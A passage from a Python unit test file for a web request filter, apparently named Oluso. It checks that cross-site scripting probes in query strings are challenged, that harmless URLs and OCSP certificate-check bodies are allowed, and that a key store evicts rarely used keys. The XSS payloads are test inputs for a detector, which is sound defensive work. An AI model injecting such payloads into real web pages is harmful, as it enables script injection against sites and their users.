    def test_script_in_the_query_is_challenged(self):
        for value in ("<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(1)",
                      "java\tscript:alert(document.domain)", "%3Cscript%3Ealert(1)%3C/script%3E"):
            with self.subTest(value=value):
                request = req("/search", query="q=" + quote(value))
                found = keys(request)
                self.assertIn("script_injection", found)
                self.assertNotIn("injection_probe", found)
                self.assertEqual(self.decide(request).verdict, "challenge")

    def test_script_in_a_body_is_not_raised(self):
        request = post({"html": "<script src=https://cdn.example.com/embed.js></script>"}, path="/settings/embed")
        found = keys(request)
        self.assertIn("injection_probe", found)
        self.assertNotIn("script_injection", found)
        self.assertEqual(self.decide(request).verdict, "allow")

    def test_ordinary_urls_are_left_alone(self):
        for path, q in (("/blog/javascript-tips", ""), ("/search", "q=javascript+tutorial"),
                        ("/search", "q=movie+scripts"), ("/docs", "topic=" + quote("<scripts>")),
                        ("/r", "next=" + quote("https://example.com/javascript:void"))):
            with self.subTest(path=path, q=q):
                self.assertNotIn("script_injection", keys(req(path, query=q)))


class BinaryBodyTests(unittest.TestCase):
    """Browsers post binary certificate checks (OCSP) all day. Another engine's traversal rule read across such a body
    into the user agent's "Windows" and blocked 14,869 of them in a public lab capture; Oluso must keep allowing them."""

    FIREFOX_WINDOWS = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:150.0) Gecko/20100101 Firefox/150.0"
    OCSP = bytes.fromhex("3051304f304d304b3049300906052b0e03021a05000414105fa17ad308c88c27e1a3cb4f9d0e2b6c7d8e9f"
                         "a00414c3b1c9e7f0a2d4e6f8091a2b3c4d5e6f708192a3b40210012f8c3e5d7a9b0c1d2e3f405162738495")

    def test_a_certificate_check_is_allowed(self):
        headers = {"user-agent": self.FIREFOX_WINDOWS, "accept": "*/*", "accept-language": "en-US,en;q=0.5",
                   "accept-encoding": "gzip, deflate", "content-type": "application/ocsp-request"}
        request = Request.build("POST", "ocsp.example.com", "/", headers, body=self.OCSP, ip="198.51.100.7")
        self.assertFalse({s.key for s in request_signals(request, RP)} & {"injection_probe", "script_injection",
                                                                          "sql_injection", "command_injection"})
        from oluso import templates
        engine = Engine(load_policy(templates.template("basic")), RP, store=MemoryStore(), clock=lambda: 1000.0)
        self.assertEqual(engine.decide(request).verdict, "allow")


class StoreTests(unittest.TestCase):
    def test_keys_used_once_go_first(self):
        store = MemoryStore(max_keys=10)
        for n in range(5):
            for _ in range(3):
                store.hit(f"active{n}", 600, 1.0)
        store.flag("flag", 600, "block|x", 1.0)
        for n in range(100):
            store.hit(f"once{n}", 600, 2.0)
        self.assertEqual([store.count(f"active{n}", 600, 3.0) for n in range(5)], [3] * 5)
        self.assertEqual(store.flag_reason("flag", 3.0), "block|x")
        self.assertEqual(store.count("once0", 600, 3.0), 0)


if __name__ == "__main__":
    unittest.main()
